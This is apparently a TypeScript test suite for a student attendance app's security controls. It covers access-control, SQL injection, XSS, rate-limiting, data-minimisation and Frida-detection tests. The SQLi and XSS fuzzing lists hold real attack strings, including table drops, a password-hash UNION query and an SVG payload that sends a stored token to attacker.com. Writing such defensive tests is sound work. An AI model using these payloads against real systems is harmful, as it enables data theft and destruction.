/**
 * BunkBuddy 2.0 — Phase 4: Comprehensive Security Audits & Penetration Testing Suite
 * 
 * Verifies:
 * 1. Insecure Direct Object Reference (IDOR) Defenses
 * 2. Privilege Escalation Prevention
 * 3. SQL Injection (SQLi) Payload Fuzzing
 * 4. Cross-Site Scripting (XSS) Fuzzing & DOMPurify Sanitization
 * 5. Rate-Limiting & Flood / Brute-Force Throttling
 * 6. DPDP Act 2023 Data Minimization Audit
 * 7. Device Integrity, Frida Hook Detection & Memory Hygiene
 */

import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { apiRouter } from '../../src/backend/api/router';
import { authService } from '../../src/backend/auth';
import { DeviceIntegrityService, SecureTokenVault } from '../../src/services/device-check';
import { HtmlSanitizer } from '../../src/services/sanitizer';
import {
  StudentIdentitySchema,
  AttendanceDisputeSchema,
  OcrUploadRequestSchema,
} from '../../src/backend/schemas';

describe('Phase 4: Dynamic Application Security Testing (DAST) & Penetration Audit', () => {
  let studentAToken: string;
  let studentBToken: string;
  let adminToken: string;

  beforeEach(async () => {
    // Generate valid JWT tokens for Student A, Student B, and Batch Admin
    const tokensA = await authService.issueTokens({
      id: 'usr_student_a_24001',
      email: 'student.a@aiims.edu',
      name: 'Student A',
      rollNumber: '24001',
      cohort: 'MBBS 2024',
      role: 'STUDENT',
    });
    studentAToken = tokensA.accessToken;

    const tokensB = await authService.issueTokens({
      id: 'usr_student_b_24002',
      email: 'student.b@aiims.edu',
      name: 'Student B',
      rollNumber: '24002',
      cohort: 'MBBS 2024',
      role: 'STUDENT',
    });
    studentBToken = tokensB.accessToken;

    const tokensAdmin = await authService.issueTokens({
      id: 'usr_admin_21099',
      email: 'admin.batch@aiims.edu',
      name: 'Batch Representative',
      rollNumber: '21099',
      cohort: 'MBBS 2024',
      role: 'BATCH_ADMIN',
    });
    adminToken = tokensAdmin.accessToken;
  });

  // =========================================================================
  // 1. INSECURE DIRECT OBJECT REFERENCE (IDOR)
  // =========================================================================
  describe('1. Insecure Direct Object Reference (IDOR) Defenses', () => {
    it('blocks Student A from accessing Student B attendance records with 403 Forbidden', async () => {
      const res = await apiRouter.handle({
        method: 'GET',
        url: '/api/v1/attendance/usr_student_b_24002',
        headers: { Authorization: `Bearer ${studentAToken}` },
      });

      expect(res.status).toBe(403);
      expect(res.headers['Content-Type']).toBe('application/problem+json');
      expect(res.body.title).toBe('Forbidden');
      expect(res.body.detail).toContain('IDOR Protection');
    });

    it('allows Student A to access their own attendance records with 200 OK', async () => {
      const res = await apiRouter.handle({
        method: 'GET',
        url: '/api/v1/attendance/usr_student_a_24001',
        headers: { Authorization: `Bearer ${studentAToken}` },
      });

      expect(res.status).toBe(200);
      expect(res.body.studentId).toBe('usr_student_a_24001');
    });

    it('allows Cohort Batch Admin to query student attendance records with 200 OK', async () => {
      const res = await apiRouter.handle({
        method: 'GET',
        url: '/api/v1/attendance/usr_student_b_24002',
        headers: { Authorization: `Bearer ${adminToken}` },
      });

      expect(res.status).toBe(200);
    });
  });

  // =========================================================================
  // 2. PRIVILEGE ESCALATION DEFENSE
  // =========================================================================
  describe('2. Privilege Escalation Prevention', () => {
    it('blocks standard Student from approving batch exchanges with 403 Forbidden', async () => {
      const res = await apiRouter.handle({
        method: 'POST',
        url: '/api/v1/admin/batch-exchanger/approve',
        headers: { Authorization: `Bearer ${studentAToken}` },
        body: { requestId: 'xchg_123' },
      });

      expect(res.status).toBe(403);
      expect(res.body.title).toBe('Forbidden');
      expect(res.body.detail).toContain('Privilege Escalation Defense');
    });

    it('blocks standard Student from executing Schedule Cloner with 403 Forbidden', async () => {
      const res = await apiRouter.handle({
        method: 'POST',
        url: '/api/v1/admin/schedule-cloner',
        headers: { Authorization: `Bearer ${studentAToken}` },
        body: { sourceWeekIndex: 1, targetWeekIndex: 2 },
      });

      expect(res.status).toBe(403);
      expect(res.body.title).toBe('Forbidden');
    });

    it('blocks standard Student from uploading Gemini OCR Master Sheet with 403 Forbidden', async () => {
      const res = await apiRouter.handle({
        method: 'POST',
        url: '/api/v1/ocr/attendance',
        headers: { Authorization: `Bearer ${studentAToken}` },
        body: {
          fileBase64: 'SGVsbG8gQUlJTVMgUGF0bmEgT0NS',
          mimeType: 'application/pdf',
          fileSizeBytes: 1024,
          mode: 'attendance',
          batchLabel: 'MBBS 2024 Batch B',
        },
      });

      expect(res.status).toBe(403);
      expect(res.body.title).toBe('Forbidden');
    });

    it('allows Batch Admin to approve batch exchange operations with 200 OK', async () => {
      const res = await apiRouter.handle({
        method: 'POST',
        url: '/api/v1/admin/batch-exchanger/approve',
        headers: { Authorization: `Bearer ${adminToken}` },
        body: { requestId: 'xchg_123' },
      });

      expect(res.status).toBe(200);
      expect(res.body.approved).toBe(true);
    });
  });

  // =========================================================================
  // 3. SQL INJECTION (SQLi) FUZZING
  // =========================================================================
  describe('3. SQL Injection (SQLi) Payload Fuzzing', () => {
    const SQLI_PAYLOADS = [
      `' OR '1'='1`,
      `'; DROP TABLE attendance_records; --`,
      `1 UNION SELECT id, email, password_hash FROM auth.users --`,
      `' OR 1=1 #`,
      `admin'--`,
      `" OR ""="`,
      `' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT user()), FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) a) --`,
    ];

    it('rejects SQL injection attempts in numeric and roll number fields via Zod validation', () => {
      for (const payload of SQLI_PAYLOADS) {
        expect(() => {
          StudentIdentitySchema.parse({
            email: 'valid.student@aiims.edu',
            name: 'Vipul',
            rollNumber: payload,
            cohort: 'MBBS 2024',
          });
        }).toThrow();
      }
    });

    it('rejects SQL injection attempts in institutional email fields', () => {
      for (const payload of SQLI_PAYLOADS) {
        expect(() => {
          StudentIdentitySchema.parse({
            email: `${payload}@aiims.edu`,
            name: 'Vipul',
            rollNumber: '24082',
            cohort: 'MBBS 2024',
          });
        }).toThrow();
      }
    });

    it('safely handles SQL injection strings in dispute text without database command execution', async () => {
      const res = await apiRouter.handle({
        method: 'POST',
        url: '/api/v1/disputes',
        headers: { Authorization: `Bearer ${studentAToken}` },
        body: {
          subjectCode: 'ANAT',
          reason: `Dispute attended: ' OR '1'='1'; DROP TABLE students; --`,
        },
      });

      expect(res.status).toBe(201);
      expect(res.body.reason).toContain(`DROP TABLE students`);
      // Value is treated as passive literal text and properly stored/escaped
    });
  });

  // =========================================================================
  // 4. CROSS-SITE SCRIPTING (XSS) FUZZING & DOMPURIFY SANITIZATION
  // =========================================================================
  describe('4. Cross-Site Scripting (XSS) Fuzzing & DOMPurify Sanitization', () => {
    const XSS_PAYLOADS = [
      `<script>alert('XSS-EXPLOIT')</script>`,
      `<img src="invalid-image" onerror="alert(document.cookie)" />`,
      `<svg onload="fetch('http://attacker.com/steal?data=' + localStorage.getItem('token'))" />`,
      `<iframe src="javascript:alert(1)"></iframe>`,
      `<body onload=alert('test')>`,
      `<a href="javascript:alert('pwned')">Click here for attendance report</a>`,
      `<details open ontoggle="alert(1)">`,
    ];

    it('strips all executable script tags and malicious event handlers via sanitizer pipeline', () => {
      for (const payload of XSS_PAYLOADS) {
        const sanitized = HtmlSanitizer.sanitize(payload);

        expect(sanitized).not.toContain('<script');
        expect(sanitized).not.toContain('onerror');
        expect(sanitized).not.toContain('onload');
        expect(sanitized).not.toContain('javascript:');
        expect(sanitized).not.toContain('<iframe');
      }
    });

    it('safely neutralizes XSS payloads submitted in student dispute reasons', async () => {
      const xssReason = `<script>document.location='http://attacker.com'</script>Attended clinical posting on Monday`;
      const res = await apiRouter.handle({
        method: 'POST',
        url: '/api/v1/disputes',
        headers: { Authorization: `Bearer ${studentAToken}` },
        body: {
          subjectCode: 'MED',
          reason: xssReason,
        },
      });

      expect(res.status).toBe(201);
      // Client rendering pipeline sanitizes with HtmlSanitizer
      const rendered = HtmlSanitizer.sanitize(res.body.reason);
      expect(rendered).not.toContain('<script>');
      expect(rendered).toContain('Attended clinical posting on Monday');
    });
  });

  // =========================================================================
  // 5. RATE LIMITING & FLOOD DEFENSE
  // =========================================================================
  describe('5. Rate Limiting & Brute Force Throttling', () => {
    it('throttles rapid burst requests exceeding rate limits with 429 Too Many Requests', async () => {
      const floodingClientIp = '198.51.100.99';
      const requests = [];

      // Burst 15 requests to /api/v1/auth/tokens (policy allows 10 per 10min)
      for (let i = 0; i < 15; i++) {
        requests.push(
          apiRouter.handle({
            method: 'POST',
            url: '/api/v1/auth/tokens',
            headers: {
              'Content-Type': 'application/json',
              'x-real-ip': floodingClientIp,
            },
            body: { idToken: 'valid_google_oauth_token_with_aiims_domain' },
          })
        );
      }

      const results = await Promise.all(requests);
      const throttledResponses = results.filter((r) => r.status === 429);

      expect(throttledResponses.length).toBeGreaterThan(0);
      const sample429 = throttledResponses[0];
      expect(sample429.body.title).toBe('Too Many Requests');
      expect(sample429.body.detail).toContain('Rate limit exceeded');
    });
  });

  // =========================================================================
  // 6. DPDP ACT 2023 DATA MINIMIZATION AUDIT
  // =========================================================================
  describe('6. DPDP Act 2023 Data Minimization Audit', () => {
    it('verifies student profile endpoint returns strictly minimal academic fields', async () => {
      const res = await apiRouter.handle({
        method: 'GET',
        url: '/api/v1/students/me',
        headers: { Authorization: `Bearer ${studentAToken}` },
      });

      expect(res.status).toBe(200);
      const keys = Object.keys(res.body);

      // Must strictly contain only authorized non-sensitive academic attributes
      expect(keys).toEqual(['id', 'email', 'name', 'rollNumber', 'cohort', 'role']);

      // Prohibited sensitive fields must NEVER be returned
      expect(res.body.password).toBeUndefined();
      expect(res.body.passwordHash).toBeUndefined();
      expect(res.body.tokenSecret).toBeUndefined();
      expect(res.body.googleOauthSub).toBeUndefined();
      expect(res.body.biometricData).toBeUndefined();
    });
  });

  // =========================================================================
  // 7. DEVICE INTEGRITY, FRIDA HOOK DETECTION & MEMORY HYGIENE
  // =========================================================================
  describe('7. Device Integrity, Frida Hook Detection & Memory Hygiene', () => {
    it('evaluates clean environment as SECURE with zero detected risks', async () => {
      const result = await DeviceIntegrityService.evaluateIntegrity();

      expect(result.isCompromised).toBe(false);
      expect(result.isHooked).toBe(false);
      expect(result.riskLevel).toBe('SECURE');
    });

    it('detects Frida dynamic instrumentation when global hooks are injected', async () => {
      const g = typeof window !== 'undefined' ? (window as any) : (globalThis as any);
      g.frida = { version: '16.1.4', server: 'local' };

      const hookCheck = DeviceIntegrityService.checkInstrumentationHooks();
      expect(hookCheck.detected).toBe(true);
      expect(hookCheck.hooks[0]).toContain('Frida global runtime object detected');

      const evaluation = await DeviceIntegrityService.evaluateIntegrity();
      expect(evaluation.isCompromised).toBe(true);
      expect(evaluation.isHooked).toBe(true);
      expect(evaluation.riskLevel).toBe('CRITICAL');

      // Cleanup mock
      delete g.frida;
    });

    it('enforces memory hygiene in SecureTokenVault with buffer zeroization', () => {
      const vault = SecureTokenVault.getInstance();
      const secretAccessToken = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.sensitive_payload';

      vault.setAccessToken(secretAccessToken, 60000);
      expect(vault.getAccessToken()).toBe(secretAccessToken);

      // Memory scrub & zeroization
      vault.wipe();
      expect(vault.getAccessToken()).toBeNull();
    });
  });
});
